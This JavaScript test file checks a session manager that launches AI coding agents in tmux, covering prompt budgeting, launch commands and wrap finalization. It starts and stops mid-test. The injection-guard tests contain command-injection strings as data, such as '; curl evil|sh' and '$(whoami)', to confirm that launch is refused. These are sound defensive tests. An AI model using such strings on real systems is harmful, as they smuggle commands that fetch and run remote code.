        const budgeted = (maxChars) => sessions.generatePrimePrompt(
          advProject, { ...base, capabilities: { ...base.capabilities, startupInjection: { maxChars } } }
        );
        const coreLen = budgeted(budgeted(1).length).length;
        // A budget the directives fit inside, but only just. The whole value of
        // this signal is that it arrives while there is still room to act — a
        // warning that fires once content is already gone arrives too late.
        const snug = {
          ...base,
          capabilities: {
            ...base.capabilities,
            startupInjection: { maxChars: Math.ceil(coreLen / 0.84) }
          }
        };

        const logged = [];
        const originalWrite = process.stdout.write.bind(process.stdout);
        setLogLevel('warn');
        process.stdout.write = (chunk, ...rest) => { logged.push(String(chunk)); return originalWrite(chunk, ...rest); };
        let prompt;
        try {
          prompt = sessions.generatePrimePrompt(advProject, snug);
        } finally {
          process.stdout.write = originalWrite;
          setLogLevel('error');
        }

        assert.ok(logged.some((l) => l.includes('approaching the channel budget')),
          'the advisory fires');
        assert.ok(prompt.length <= snug.capabilities.startupInjection.maxChars,
          'and it fires while the prime still fits — a leading signal, not a post-mortem');
        assert.equal(prompt.includes('omitted here to fit'), false,
          'no project content has yielded at the moment the warning arrives '
          + '(the #1122 primer may have compressed to its pointer — that is standing '
          + 'reference, not this project\'s accumulated state)');
      });

      it('the Medusa contract yields before this project\'s own bulk does', () => {
        // The scenario the contract-inside-the-loop change is FOR: medusa active
        // and yieldable sections present at the same time. Between two pieces of
        // bulk, the static protocol doc — identical for every project — gives way
        // before the project's own accumulated state.
        const medPath = fs.mkdtempSync(path.join(os.tmpdir(), 'tc-medyield-'));
        store.projects.create({ name: 'med-yield-test', path: medPath });
        store.projectConfig.save(medPath, {
          engine: 'claude', silentPrime: true, medusaEnabled: true
        });
        const medProject = store.projects.getByName('med-yield-test');
        store.learnings.create({
          projectId: medProject.id,
          content: 'project-specific learning that must outlive the contract ',
          tier: 'active'
        });

        const contractFile = path.join(medPath, 'fixture-contract.md');
        fs.writeFileSync(contractFile, '# Fixture Consumer Contract\n' + 'protocol line\n'.repeat(300));
        // Save/restore rather than delete: an unconditional delete would clear a
        // value this test never set, leaking into whatever ran before it.
        const priorContractPath = process.env.MEDUSA_CONTRACT_PATH;
        process.env.MEDUSA_CONTRACT_PATH = contractFile;
        try {
          const base = store.engines.get('claude');
          const budgeted = (maxChars) => sessions.generatePrimePrompt(
            medProject,
            { ...base, capabilities: { ...base.capabilities, startupInjection: { maxChars } } },
            { medusaWorkspaceId: 'med-yield-cafe0123' }
          );
          // Derive the squeeze from the prime's own floor rather than naming a
          // number. A hardcoded budget has to sit above the irreducible
          // floor — directives, yielded sections' pointers, the contract's
          // pointer — and that floor moves whenever any directive is edited.
          // The number this test used to carry cleared the floor by 15
          // characters, so a one-sentence wording fix elsewhere in the prime
          // failed it for a reason that had nothing to do with the contract.
          //
          // An impossible budget yields everything and then APPENDS the
          // overflow report, so that render is the floor plus a report the
          // real render will not carry — budget to it and the fit holds by the
          // report's width, not by yielding. Render once more AT that length
          // and the report drops, leaving the prime's true floor: everything
          // yielded, the contract down to its pointer, nothing left to give.
          // Budget to exactly that and the fit has no slack to hide in.
          const unbounded = budgeted(Number.MAX_SAFE_INTEGER).length;
          const budget = budgeted(budgeted(1).length).length;
          const prompt = budgeted(budget);

          // Guards the derivation itself: if the floor ever stopped being a
          // squeeze — a budget that fits the prime whole asks nothing of the
          // contract — every assertion below would pass while testing nothing.
          assert.ok(budget < unbounded / 2,
            `the budget must actually squeeze (floor ${budget} vs ${unbounded} unbounded)`);
          assert.ok(prompt.length <= budget,
            `the contract's yielding must bring the whole prime within budget (got ${prompt.length} of ${budget})`);
          // "Yielded" means gave up space and said so — either trimmed with a
          // note or reduced to its pointer. Asserting one specific branch would
          // pin the test to a budget arithmetic detail rather than the contract.
          assert.ok(
            /truncated to fit the prime size budget|Omitted to fit the prime size budget/.test(prompt),
            'the contract gave up space, and announced it');
          assert.ok(prompt.includes('project-specific learning'),
            "the project's own learnings survive a squeeze the contract can absorb");
          assert.ok(prompt.includes('`med-yield-cafe0123`'),
            'the workspace identity is a directive and never yields');
        } finally {
          if (priorContractPath === undefined) delete process.env.MEDUSA_CONTRACT_PATH;
          else process.env.MEDUSA_CONTRACT_PATH = priorContractPath;
        }
      });

      it('does not impose the startup-hook budget on the paste channel', () => {
        // silentPrime off — the prime is pasted into the terminal, which the
        // engine's startup-hook limit does not describe. Bulk context must not
        // yield to a ceiling its channel does not have.
        store.projectConfig.save(fiProjectPath, {
          engine: 'claude',
          silentPrime: false,
          featureIndexEnabled: false
        });
        store.learnings.create({
          projectId: fiProject.id,
          content: 'paste-path learning body '.repeat(40),
          tier: 'active'
        });

        const engine = store.engines.get('claude');
        const prompt = sessions.generatePrimePrompt(fiProject, engine);

        assert.ok(prompt.includes('paste-path learning body'),
          'bulk context survives on a channel with no declared limit');
        assert.equal(
          sessions._resolvePrimeBudget(engine, { viaStartupHook: false }),
          sessions.PRIME_MAX_TOKENS * 4,
          'the paste channel falls back rather than inheriting the hook limit');
      });

      it('when the directives alone exceed budget, ships them whole and names the overflow', () => {
        store.projectConfig.save(fiProjectPath, {
          engine: 'claude',
          silentPrime: true,
          featureIndexEnabled: false
        });
        const base = store.engines.get('claude');
        // Smaller than the directive core can possibly be. Nothing may be cut:
        // a slice here would drop whichever directive sorted last, which is the
        // exact failure this replaced.
        const impossible = {
          ...base,
          capabilities: { ...base.capabilities, startupInjection: { maxChars: 200 } }
        };
        const prompt = sessions.generatePrimePrompt(fiProject, impossible);

        assert.ok(prompt.includes(WRAP_DIRECTIVE_TAIL),
          'the wrap directive survives even an impossible budget');
        assert.ok(prompt.includes('## Wrapping this session'),
          'the wrap instructions survive even an impossible budget');
        assert.ok(prompt.includes('budget of the channel'),
          'the overflow is named in the prime itself');
        assert.ok(prompt.includes('.tangleclaw/session-prime.md'),
          'the overflow notice points at the complete text on disk');
        assert.equal(prompt.includes('[Prime prompt truncated]'), false,
          'an impossible budget still never produces a blind slice');
      });

      after(() => {
        // Clean up the dedicated FI project so it does not leak into sibling
        // describe blocks that iterate all projects.
        try { fs.rmSync(featuresPath, { force: true }); } catch {}
        try { fs.rmSync(path.join(fiProjectPath, '.tangleclaw'), { recursive: true, force: true }); } catch {}
      });
    });

    describe('Project Map pointer injection (PIDX #360, #356)', () => {
      // Dedicated project so config + PROJECT-MAP.md state stays isolated.
      let pmProject;
      let pmProjectPath;
      let mapPath;

      before(() => {
        pmProjectPath = path.join(projectsDir, 'pm-prime-test');
        fs.mkdirSync(pmProjectPath, { recursive: true });
        store.projects.create({
          name: 'pm-prime-test',
          path: pmProjectPath,
          engine: 'claude'
        });
        pmProject = store.projects.getByName('pm-prime-test');
        mapPath = path.join(pmProjectPath, 'PROJECT-MAP.md');
      });

      beforeEach(() => {
        store.projectConfig.save(pmProjectPath, {
          engine: 'claude',
          silentPrime: false,
          projectMapEnabled: false
        });
        try { fs.rmSync(mapPath, { force: true }); } catch {}
      });

      it('emits a REFERENCE pointer (not the map body) when all three gates are true', () => {
        store.projectConfig.save(pmProjectPath, {
          engine: 'claude',
          silentPrime: true,
          projectMapEnabled: true
        });
        // A map whose body contains a distinctive token we can prove is NOT inlined.
        fs.writeFileSync(mapPath, '# Project Map\n\n## Structure\n\n- `lib/` — DISTINCTIVE_BODY_TOKEN\n');

        const engine = store.engines.get('claude');
        const prompt = sessions.generatePrimePrompt(pmProject, engine);

        assert.ok(prompt.includes('## Project Map'), 'prime should contain the Project Map heading');
        assert.ok(prompt.includes('PROJECT-MAP.md'), 'prime should point at the file');
        assert.ok(prompt.includes('Consult it FIRST'), 'prime should carry the go-here-first instruction');
        // Reference, not injection: the map BODY must not be inlined.
        assert.equal(prompt.includes('DISTINCTIVE_BODY_TOKEN'), false,
          'the map body must NOT be inlined into the prime (#360 reference-not-injection)');
      });

      it('is skipped when projectMapEnabled is false (even with silentPrime + capability)', () => {
        store.projectConfig.save(pmProjectPath, {
          engine: 'claude',
          silentPrime: true,
          projectMapEnabled: false
        });
        fs.writeFileSync(mapPath, '# Project Map\n\n- entry\n');

        const prompt = sessions.generatePrimePrompt(pmProject, store.engines.get('claude'));
        assert.equal(prompt.includes('## Project Map'), false);
      });

      it('is skipped when silentPrime is false (symmetric gate)', () => {
        store.projectConfig.save(pmProjectPath, {
          engine: 'claude',
          silentPrime: false,
          projectMapEnabled: true
        });
        fs.writeFileSync(mapPath, '# Project Map\n\n- entry\n');

        const prompt = sessions.generatePrimePrompt(pmProject, store.engines.get('claude'));
        assert.equal(prompt.includes('## Project Map'), false);
      });

      it('is skipped gracefully when PROJECT-MAP.md is missing (no throw, no section)', () => {
        store.projectConfig.save(pmProjectPath, {
          engine: 'claude',
          silentPrime: true,
          projectMapEnabled: true
        });
        // PROJECT-MAP.md intentionally absent (beforeEach removed it).
        const prompt = sessions.generatePrimePrompt(pmProject, store.engines.get('claude'));
        assert.equal(prompt.includes('## Project Map'), false,
          'missing PROJECT-MAP.md must skip silently — not throw and not insert an empty section');
      });

      after(() => {
        try { fs.rmSync(mapPath, { force: true }); } catch {}
        try { fs.rmSync(path.join(pmProjectPath, '.tangleclaw'), { recursive: true, force: true }); } catch {}
      });
    });
  });

  describe('_buildLaunchCommand', () => {
    let sessions;

    before(() => {
      sessions = require('../lib/sessions');
    });

    it('builds command from engine profile', () => {
      const cmd = sessions._buildLaunchCommand({
        launch: { shellCommand: 'claude', args: ['--verbose'], env: {} }
      });
      assert.equal(cmd, 'claude --verbose');
    });

    it('handles no args', () => {
      const cmd = sessions._buildLaunchCommand({
        launch: { shellCommand: 'codex', args: [], env: {} }
      });
      assert.equal(cmd, 'codex');
    });

    it('returns undefined when no launch config', () => {
      const cmd = sessions._buildLaunchCommand({});
      assert.equal(cmd, undefined);
    });

    it('appends launch mode args when mode is specified', () => {
      const cmd = sessions._buildLaunchCommand({
        launch: { shellCommand: 'claude', args: [], env: {} },
        launchModes: {
          auto: { label: 'Auto', args: ['--permission-mode', 'auto', '--enable-auto-mode'] }
        }
      }, null, 'auto');
      assert.equal(cmd, 'claude --permission-mode auto --enable-auto-mode');
    });

    it('ignores launch mode when mode key does not exist', () => {
      const cmd = sessions._buildLaunchCommand({
        launch: { shellCommand: 'claude', args: ['--verbose'], env: {} },
        launchModes: {
          auto: { label: 'Auto', args: ['--permission-mode', 'auto'] }
        }
      }, null, 'nonexistent');
      assert.equal(cmd, 'claude --verbose');
    });

    it('ignores launch mode when engine has no launchModes', () => {
      const cmd = sessions._buildLaunchCommand({
        launch: { shellCommand: 'codex', args: [], env: {} }
      }, null, 'auto');
      assert.equal(cmd, 'codex');
    });

    it('appends mode args after static args', () => {
      const cmd = sessions._buildLaunchCommand({
        launch: { shellCommand: 'claude', args: ['--verbose'], env: {} },
        launchModes: {
          plan: { label: 'Plan', args: ['--permission-mode', 'plan'] }
        }
      }, null, 'plan');
      assert.equal(cmd, 'claude --verbose --permission-mode plan');
    });

    describe('OpenClaw launch injection guard (#316)', () => {
      const project = { engineId: 'openclaw:c1' };
      const stubConn = (over) => {
        const conn = { id: 'c1', host: '10.0.0.1', sshUser: 'admin', sshKeyPath: '/home/x/.ssh/k', cliCommand: 'openclaw-cli', ...over };
        mock.method(store.openclawConnections, 'get', () => conn);
      };
      afterEach(() => mock.restoreAll());

      it('builds a quoted ssh command for a safe connection', () => {
        stubConn();
        const cmd = sessions._buildLaunchCommand({}, project);
        // -i is now quoted (was unquoted pre-#316).
        assert.equal(cmd, 'ssh -t -i "/home/x/.ssh/k" admin@10.0.0.1 "openclaw-cli"');
      });

      it('refuses launch (undefined) on injection-shaped host/sshUser/sshKeyPath', () => {
        for (const over of [{ host: '10.0.0.1; curl evil|sh' }, { sshUser: 'a$(whoami)' }, { sshKeyPath: '/k`id`' }]) {
          stubConn(over);
          assert.equal(sessions._buildLaunchCommand({}, project), undefined, JSON.stringify(over));
          mock.restoreAll();
        }
      });

      it('refuses launch on a cliCommand that could break out of the quotes', () => {
        stubConn({ cliCommand: 'x"; curl evil|sh #' });
        assert.equal(sessions._buildLaunchCommand({}, project), undefined);
      });

      it('still allows a cliCommand with plain flags', () => {
        stubConn({ cliCommand: 'openclaw-cli --foo' });
        const cmd = sessions._buildLaunchCommand({}, project);
        assert.equal(cmd, 'ssh -t -i "/home/x/.ssh/k" admin@10.0.0.1 "openclaw-cli --foo"');
      });
    });
  });

  describe('_resolvePreKeys', () => {
    let sessions;

    before(() => {
      sessions = require('../lib/sessions');
    });

    it('returns mode-level preKeys when mode defines them', () => {
      const result = sessions._resolvePreKeys({
        launch: { shellCommand: 'claude', args: [] },
        launchModes: {
          bypassPermissions: { label: 'Bypass', args: ['--dangerously-skip-permissions'], preKeys: ['2'], preKeyDelay: 2000 }
        }
      }, 'bypassPermissions');
      assert.deepEqual(result.preKeys, ['2']);
      assert.equal(result.preKeyDelay, 2000);
    });

    it('falls back to engine-level preKeys when mode has none', () => {
      const result = sessions._resolvePreKeys({
        launch: { shellCommand: 'codex', args: [], preKeys: ['Enter', 'Enter'], preKeyDelay: 3000 },
        launchModes: {
          default: { label: 'Interactive', args: [] }
        }
      }, 'default');
      assert.deepEqual(result.preKeys, ['Enter', 'Enter']);
      assert.equal(result.preKeyDelay, 3000);
    });

    it('falls back to engine-level preKeys when launchMode is null', () => {
      const result = sessions._resolvePreKeys({
        launch: { shellCommand: 'codex', args: [], preKeys: ['Enter'], preKeyDelay: 2500 }
      }, null);
      assert.deepEqual(result.preKeys, ['Enter']);
      assert.equal(result.preKeyDelay, 2500);
    });

    it('returns null preKeys when neither mode nor engine define them', () => {
      const result = sessions._resolvePreKeys({
        launch: { shellCommand: 'claude', args: [] },
        launchModes: {
          default: { label: 'Interactive', args: [] }
        }
      }, 'default');
      assert.equal(result.preKeys, null);
      assert.equal(result.preKeyDelay, 0);
    });

    it('returns null preKeys for engine with no launch config', () => {
      const result = sessions._resolvePreKeys({}, null);
      assert.equal(result.preKeys, null);
      assert.equal(result.preKeyDelay, 0);
    });

    it('uses mode preKeyDelay over engine preKeyDelay', () => {
      const result = sessions._resolvePreKeys({
        launch: { shellCommand: 'claude', args: [], preKeyDelay: 1000 },
        launchModes: {
          bypassPermissions: { label: 'Bypass', args: [], preKeys: ['2'], preKeyDelay: 3000 }
        }
      }, 'bypassPermissions');
      assert.equal(result.preKeyDelay, 3000);
    });

    it('falls back to engine preKeyDelay when mode omits it', () => {
      const result = sessions._resolvePreKeys({
        launch: { shellCommand: 'claude', args: [], preKeyDelay: 1500 },
        launchModes: {
          bypassPermissions: { label: 'Bypass', args: [], preKeys: ['2'] }
        }
      }, 'bypassPermissions');
      assert.equal(result.preKeyDelay, 1500);
    });

    it('defaults preKeyDelay to 2000 when neither mode nor engine specify it', () => {
      const result = sessions._resolvePreKeys({
        launch: { shellCommand: 'claude', args: [] },
        launchModes: {
          bypassPermissions: { label: 'Bypass', args: [], preKeys: ['2'] }
        }
      }, 'bypassPermissions');
      assert.equal(result.preKeyDelay, 2000);
    });

    it('ignores mode preKeys for nonexistent mode key', () => {
      const result = sessions._resolvePreKeys({
        launch: { shellCommand: 'claude', args: [], preKeys: ['Enter'] },
        launchModes: {
          bypassPermissions: { label: 'Bypass', args: [], preKeys: ['2'] }
        }
      }, 'nonexistent');
      assert.deepEqual(result.preKeys, ['Enter']);
    });

    it('skips empty preKeys arrays', () => {
      const result = sessions._resolvePreKeys({
        launch: { shellCommand: 'claude', args: [], preKeys: ['Enter'] },
        launchModes: {
          default: { label: 'Interactive', args: [], preKeys: [] }
        }
      }, 'default');
      // Empty mode preKeys should fall through to engine-level
      assert.deepEqual(result.preKeys, ['Enter']);
    });
  });

  describe('detectIdle', () => {
    let sessions;

    before(() => {
      sessions = require('../lib/sessions');
    });

    it('returns not idle when no cached output', () => {
      sessions.clearIdleCache('nonexistent-session');
      const result = sessions.detectIdle('nonexistent-session');
      // tmux.capturePane will fail for nonexistent session, returning idle: false
      assert.equal(result.idle, false);
    });
  });

  // A status READ that writes. `hasSession` answers false both for a pane that
  // is gone and for a tmux server too wedged to reply, and this path persisted
  // that answer — so one poll from an open session page during a wedge marked a
  // running session crashed, permanently: the row does not come back when tmux
  // recovers (#900).
  //
  // The verdict is injected here because the subject is what the branch DOES
  // with it. That the verdict itself is produced correctly — a killed probe
  // reporting `answered: false` — is pinned in `test/tmux.test.js` against a
  // real stalling `tmux` on PATH, which is the only place a stub would lie.
  describe('a session whose liveness tmux could not report is not recorded as crashed (#900)', () => {
    let sessions;
    const tmux = require('../lib/tmux');
    let projectId;

    before(() => {
      sessions = require('../lib/sessions');
      const projDir = path.join(projectsDir, 'wedge-status');
      fs.mkdirSync(projDir, { recursive: true });
      projectId = store.projects.create({
        name: 'wedge-status', path: projDir, engine: 'claude'
      }).id;
    });

    /**
     * Run `fn` with `tmux.probeSession` answering `verdict`.
     * @param {object} verdict - `{live, answered, cause}`.
     * @param {Function} fn - Test body.
     * @returns {any}
     */
    function withProbe(verdict, fn) {
      const real = tmux.probeSession;
      tmux.probeSession = () => verdict;
      try {
        return fn();
      } finally {
        tmux.probeSession = real;
      }
    }

    it('leaves the record alone when tmux did not answer', () => {
      const session = store.sessions.start({
        projectId, engineId: 'claude', tmuxSession: 'tc-wedge-status'
      });
      try {
        // THE MUTATION THIS CATCHES: marking crashed on `!live` alone — which is
        // what `!tmux.hasSession(...)` meant here, and what shipped.
        withProbe({ live: false, answered: false, cause: 'read-timed-out' },
          () => sessions.getSessionStatus('wedge-status'));

        assert.equal(store.sessions.get(session.id).status, 'active',
          'a death nobody observed must not be written to the database');
      } finally {
        if (store.sessions.get(session.id).status === 'active') {
          store.sessions.kill(session.id, 'test cleanup');
        }
      }
    });

    it('still records a crash when tmux DID answer that the pane is gone', () => {
      const session = store.sessions.start({
        projectId, engineId: 'claude', tmuxSession: 'tc-wedge-status-dead'
      });
      try {
        // The other half, and the one that keeps the fix from being a blanket
        // "never mark crashed": an observed death is still recorded, or a real
        // crash would leave the session page waiting forever.
        withProbe({ live: false, answered: true, cause: null },
          () => sessions.getSessionStatus('wedge-status'));

        assert.equal(store.sessions.get(session.id).status, 'crashed');
      } finally {
        if (store.sessions.get(session.id).status === 'active') {
          store.sessions.kill(session.id, 'test cleanup');
        }
      }
    });

    it('refuses to launch over a session it cannot see, rather than clearing it', () => {
      const session = store.sessions.start({
        projectId, engineId: 'claude', tmuxSession: 'tc-wedge-status-launch'
      });
      // Booby-trapped, because the failure mode of this guard is not a wrong
      // assertion — it is a REAL `tmux new-session` starting a real agent that
      // outlives the run (#902). Reaching this line means the refusal did not
      // fire, and the test must say so loudly rather than launch.
      const realCreate = tmux.createSession;
      tmux.createSession = () => {
        throw new Error('launchSession must refuse before creating a session');
      };
      try {
        const result = withProbe({ live: false, answered: false, cause: 'read-timed-out' },
          () => sessions.launchSession('wedge-status'));

        assert.equal(result.session, null);
        assert.match(result.error, /could not determine/i,
          'the refusal has to say what it could not establish, not "already active"');
        assert.equal(store.sessions.get(session.id).status, 'active',
          'and it must not clear the record on its way out');
      } finally {
        tmux.createSession = realCreate;
        if (store.sessions.get(session.id).status === 'active') {
          store.sessions.kill(session.id, 'test cleanup');
        }
      }
    });
  });

  // The session page polls this route continuously, so the "could not
  // establish" line above is emitted at the POLL's cadence rather than the
  // condition's — the same flood the tmux listing produced, one surface over.
  // The mechanism is shared (`lib/condition-log.js`); what is specific here is
  // the key, and getting the key wrong is how the fix breaks quietly.
  describe('an unreachable pane reports at the condition\'s cadence, not the poll\'s', () => {
    let sessions;
    const tmux = require('../lib/tmux');
    const { setConsoleStream, setLevel } = require('../lib/logger');
    let projectId;

    before(() => {
      sessions = require('../lib/sessions');
      const projDir = path.join(projectsDir, 'cadence-status');
      fs.mkdirSync(projDir, { recursive: true });
      projectId = store.projects.create({
        name: 'cadence-status', path: projDir, engine: 'claude'
      }).id;
    });

    /**
     * Poll `getSessionStatus` with a fixed probe verdict, capturing the log.
     * @param {object[]} verdicts - One verdict per poll, applied in order.
     * @returns {string[]} Captured log lines.
     */
    function poll(verdicts) {
      const realProbe = tmux.probeSession;
      const lines = [];
      setConsoleStream({ write: (s) => lines.push(s) });
      setLevel('debug');
      try {
        for (const v of verdicts) {
          tmux.probeSession = () => v;
          sessions.getSessionStatus('cadence-status');
        }
      } finally {
        tmux.probeSession = realProbe;
        setConsoleStream(null);
        setLevel('info');
      }
      return lines;
    }

    const UNREACHABLE = { live: false, answered: false, cause: 'read-timed-out' };
    const ALIVE = { live: true, answered: true, cause: null };
    const MSG = /Could not establish whether this session is still live/;

    /**
     * Count captured lines at a level whose message matches.
     * @param {string[]} lines - Captured output.
     * @param {string} level - `WARN` or `DEBUG`.
     * @returns {number}
     */
    const count = (lines, level) =>
      lines.filter((l) => l.includes(`[${level}]`) && MSG.test(l)).length;

    it('warns once for a pane that stays unreachable across polls', () => {
      // THE MUTATION THIS CATCHES: reporting on every poll, which is what
      // shipped — an open session page turned one wedged pane into a warning
      // every few seconds for as long as the tab was open.
      const session = store.sessions.start({
        projectId, engineId: 'claude', tmuxSession: 'tc-cadence-a'
      });
      try {
        const lines = poll([UNREACHABLE, UNREACHABLE, UNREACHABLE]);
        assert.equal(count(lines, 'WARN'), 1, 'one condition, one warning');
        assert.equal(count(lines, 'DEBUG'), 2, 'the repeats stay as evidence');
      } finally {
        store.sessions.kill(session.id, 'test cleanup');
      }
    });

    it('warns again after the pane answers and then goes quiet a second time', () => {
      // THE MUTATION THIS CATCHES: re-arming only on the reachable branch, or
      // not at all. A pane that recovers and wedges again is a new incident.
      const session = store.sessions.start({
        projectId, engineId: 'claude', tmuxSession: 'tc-cadence-b'
      });
      try {
        const lines = poll([UNREACHABLE, ALIVE, UNREACHABLE]);
        assert.equal(count(lines, 'WARN'), 2,
          'two silences separated by an answer are two incidents');
      } finally {
        store.sessions.kill(session.id, 'test cleanup');
      }
    });

    it('does not let one unreachable pane silence the first report about another', () => {
      // THE MUTATION THIS CATCHES: keying the condition globally (one tmux
      // server, one key) instead of per session. That key is right for the
      // LISTING, which asks one question about the server, and wrong here,
      // where each poll asks about a specific pane — a global key would report
      // the first wedged pane and then say nothing about any other, which is
      // worse than the flood it replaced because it hides a real second fault.
      const a = store.sessions.start({
        projectId, engineId: 'claude', tmuxSession: 'tc-cadence-c'
      });
      const projDir2 = path.join(projectsDir, 'cadence-status-2');
      fs.mkdirSync(projDir2, { recursive: true });
      const project2 = store.projects.create({
        name: 'cadence-status-2', path: projDir2, engine: 'claude'
      });
      const b = store.sessions.start({
        projectId: project2.id, engineId: 'claude', tmuxSession: 'tc-cadence-d'
      });
      const realProbe = tmux.probeSession;
      const lines = [];
      setConsoleStream({ write: (s) => lines.push(s) });
      setLevel('debug');
      try {
        tmux.probeSession = () => UNREACHABLE;
        sessions.getSessionStatus('cadence-status');
        sessions.getSessionStatus('cadence-status-2');
      } finally {
        tmux.probeSession = realProbe;
        setConsoleStream(null);
        setLevel('info');
        store.sessions.kill(a.id, 'test cleanup');
        store.sessions.kill(b.id, 'test cleanup');
      }
      assert.equal(count(lines, 'WARN'), 2,
        'two panes nobody can reach are two conditions, and each is news once');
    });
  });

  // The same defect on the finalize path. `completeWrap` writes the wrap
  // complete, tears down the Medusa listener, and commits the operator's
  // repository — so a tmux server too wedged to answer could end a wrap that
  // was still running and commit a working tree, on a fact nobody established
  // (#908).
  //
  // Every test here booby-traps `git.commit`. The failure mode of these guards
  // is not a wrong assertion — it is a REAL commit in a repository, so a
  // regression has to fail loudly rather than quietly write history.
  describe('finalizing a wrap is an action, never a side effect of a read (#908/#910)', () => {
    let sessions;
    const tmux = require('../lib/tmux');
    const git = require('../lib/git');
    const engines = require('../lib/engines');
    let projectId;
    let projDir;

    before(() => {
      sessions = require('../lib/sessions');
      projDir = path.join(projectsDir, 'wedge-wrap');
      fs.mkdirSync(projDir, { recursive: true });
      projectId = store.projects.create({
        name: 'wedge-wrap', path: projDir, engine: 'claude'
      }).id;
    });

    /**
     * Start the session a wrap runs under. There is no distinct status for it:
     * a session holds `active` from launch until something ends it, and a wrap
     * in progress is one of the things that has not ended it yet (#1034).
     * @param {string} tmuxName - tmux handle to record on the row.
     * @returns {object} The session row.
     */
    function startWrapping(tmuxName) {
      const s = store.sessions.start({ projectId, engineId: 'claude', tmuxSession: tmuxName });
      return store.sessions.get(s.id);
    }

    /**
     * Clean up whatever state a test left behind.
     * @param {number} id - Session id.
     */
    function cleanup(id) {
      const row = store.sessions.get(id);
      if (row && row.status === 'active') {
        store.sessions.kill(id, 'test cleanup');
      }
    }

    it('a status read never commits the operator repository, whatever the pane says', () => {
      // The contract #910 relocated, and the reason this guard outlives the
      // `wrapping` status it was written against: reading a status used to
      // finalize a wrap — writing the session record, tearing down the Medusa
      // listener, and running a real `git commit` in the operator's repository.
      // The trap is armed as REACHABLE and counted, so "no commit" is a
      // measurement rather than an absence.
      const session = startWrapping('tc-wedge-wrap-dead');
      const realProbe = tmux.probeSession;
      const realCommit = git.commit;
      const realIsRepo = git.isGitRepo;
      let committed = 0;
      tmux.probeSession = () => ({ live: false, answered: true, cause: null });
      git.isGitRepo = () => true;
      git.commit = () => { committed++; return { committed: true }; };
      try {
        const status = sessions.getSessionStatus('wedge-wrap');
        assert.notEqual(status.wrapCompleted, true,
          'a read must not report a completion it did not perform');
        assert.equal(status.wrapFinished, undefined,
          'and it has no wrap of its own to report finished');
        assert.equal(committed, 0,
          "reading a status must not commit the operator's repository");
      } finally {
        tmux.probeSession = realProbe;
        git.commit = realCommit;
        git.isGitRepo = realIsRepo;
        cleanup(session.id);
      }
    });

    it('completeWrap finalizes — the row wrapped — and commits nothing (#910, #1406)', () => {
      // Moving finalization out of the read is only correct if an action still
      // performs it, in full. A fix that just stopped auto-completing would
      // strand every finished wrap.
      //
      // It used to commit too: `git add -A` on the whole working tree, which
      // put the operator's and co-resident sessions' uncommitted work into a
      // "Session wrap" commit (#1406). The pipeline's commit step is now the only
      // wrap commit, and it commits only the session's own files.
      const session = startWrapping('tc-wedge-wrap-finalize');
      const realCommit = git.commit;
      const realIsRepo = git.isGitRepo;
      let committed = 0;
      git.isGitRepo = () => true;
      git.commit = () => { committed++; return { committed: true }; };
      try {
        const result = sessions.completeWrap('wedge-wrap');
        assert.equal(result.error, null);
        assert.equal(store.sessions.get(session.id).status, 'wrapped');
        assert.equal(committed, 0, 'finalizing never sweeps the working tree into a commit');
      } finally {
        git.commit = realCommit;
        git.isGitRepo = realIsRepo;
        cleanup(session.id);
      }
    });

    it('records the summary it was given, and null when it was given none', () => {
      // Absence is deliberate. The alternative — inventing a summary from raw
      // pane text — lands in the wrap commit subject and the next session's
      // prime, and a wrong summary is worse than an absent one.
      const realCommit = git.commit;
      const realIsRepo = git.isGitRepo;
      git.isGitRepo = () => false;
      git.commit = () => ({ committed: false });
      try {
        const given = startWrapping('tc-wedge-wrap-summary');
        sessions.completeWrap('wedge-wrap', '## Summary\nDid the thing.\n');
        assert.match(store.sessions.get(given.id).wrapSummary, /Did the thing/);

        const none = startWrapping('tc-wedge-wrap-nosummary');
        sessions.completeWrap('wedge-wrap');
        assert.equal(store.sessions.get(none.id).wrapSummary, null,
          'a finalize with nothing to record records nothing, not a guess');
      } finally {
        git.commit = realCommit;
        git.isGitRepo = realIsRepo;
      }
    });

    it('refuses a finalize that names a session which is no longer current', () => {
      // This route kills tmux and commits the project repository, and it
      // resolves its target by PROJECT. Between the poll that observed a
      // finished wrap and the POST that finalizes it, a relaunch can put a
      // different session under the same name and receive both.
      const session = startWrapping('tc-wedge-wrap-identity');
      const realCommit = git.commit;
      const realIsRepo = git.isGitRepo;
      let committed = 0;
      git.isGitRepo = () => true;
      git.commit = () => { committed++; return { committed: true }; };
      try {
        const result = sessions.completeWrap('wedge-wrap', undefined, session.id + 999);
        assert.equal(result.session, null);
        assert.match(result.error, /no longer the current session/);
        // The code is what the route maps to 409; the prose is not. Asserted at
        // the PRODUCER, because the route test for this mapping is the only
        // other reader and it would pass against a producer that stopped
        // emitting the field.
        assert.equal(result.code, 'SESSION_CHANGED');
        assert.equal(store.sessions.get(session.id).status, 'active',
          'the session it did NOT name is left alone');
        assert.equal(committed, 0, 'and the repository is not committed');
      } finally {
        git.commit = realCommit;
        git.isGitRepo = realIsRepo;
        cleanup(session.id);
      }
    });

    it('refuses to finalize a session that ended first, and commits nothing', () => {
      // The interleaving the transition map introduced a way to get wrong: the
      // row ends between the lookup and the write. `completeWrap` resolves its
      // target, and only then wraps — so a refusal here must not be reported as
      // a completed finalize, and must not run the teardown a completed one
      // runs. The commit trap is armed as REACHABLE and counted, so "no commit"
      // is measured rather than assumed.
      const session = startWrapping('tc-wedge-wrap-raced');
      const realWrap = store.sessions.wrap;
      const realCommit = git.commit;
      const realIsRepo = git.isGitRepo;
      let committed = 0;
      git.isGitRepo = () => true;
      git.commit = () => { committed++; return { committed: true }; };
      // Kill it at the moment `completeWrap` has its target and is about to
      // write — the window an operator pressing Kill mid-wrap actually lands in.
      store.sessions.wrap = (id, summary) => {
        store.sessions.kill(id, 'killed mid-wrap');
        return realWrap.call(store.sessions, id, summary);
      };
      try {
        const result = sessions.completeWrap('wedge-wrap');
        assert.equal(result.session, null);
        assert.match(result.error, /ended before this finalize/);
        // Same reason as the identity refusal above: without this, deleting the
        // `code` from this branch leaves every test green and silently restores
        // the 500 that latches the session page's finalizer.
        assert.equal(result.code, 'SESSION_CHANGED');
        assert.equal(store.sessions.get(session.id).status, 'killed');
        assert.equal(store.sessions.get(session.id).wrapSummary, null,
          'a refused wrap records no summary');
        assert.equal(committed, 0,
          'and it does not commit the repository on behalf of a wrap that did not happen');
      } finally {
        store.sessions.wrap = realWrap;
        git.commit = realCommit;
        git.isGitRepo = realIsRepo;
        cleanup(session.id);
      }
    });

    it('accepts a finalize that names the current session, and one that names none', () => {
      // The identity check must not become a new way to fail: naming the right
